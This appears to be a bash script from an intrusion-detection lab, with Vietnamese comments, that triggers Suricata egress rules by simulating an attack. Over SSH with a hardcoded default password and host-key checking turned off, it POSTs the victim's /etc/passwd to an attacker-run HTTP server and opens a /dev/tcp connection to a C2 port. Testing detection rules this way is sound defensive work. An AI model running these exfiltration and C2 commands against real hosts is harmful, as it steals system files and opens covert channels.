#!/bin/bash
# Rò rỉ dữ liệu: gửi /etc/passwd ra ngoài qua HTTP và thử kết nối cổng C2.
# -> luật Suricata egress (EXFIL /etc/passwd, C2 cổng nghi ngờ).
source "$(dirname "$0")/common.sh"
PASS="${VICTIM_PASSWORD:-Summer2026!}"
ATK="$(python3 -c 'import socket;print(socket.gethostbyname(socket.gethostname()))' 2>/dev/null)"
banner "Rò rỉ /etc/passwd qua HTTP -> ${ATK}:8000 và kết nối C2 ${ATK}:4445"
( setsid python3 -m http.server 8000 >/tmp/exfil.log 2>&1 & )
sleep 2
sshpass -p "$PASS" ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
  "victim@$TARGET" "curl -s -m 8 -X POST --data-binary @/etc/passwd http://${ATK}:8000/up >/dev/null 2>&1 || true; timeout 4 bash -c 'exec 3<>/dev/tcp/${ATK}/4445' 2>/dev/null || true; echo 'đã thử gửi dữ liệu ra ngoài'"
sleep 3
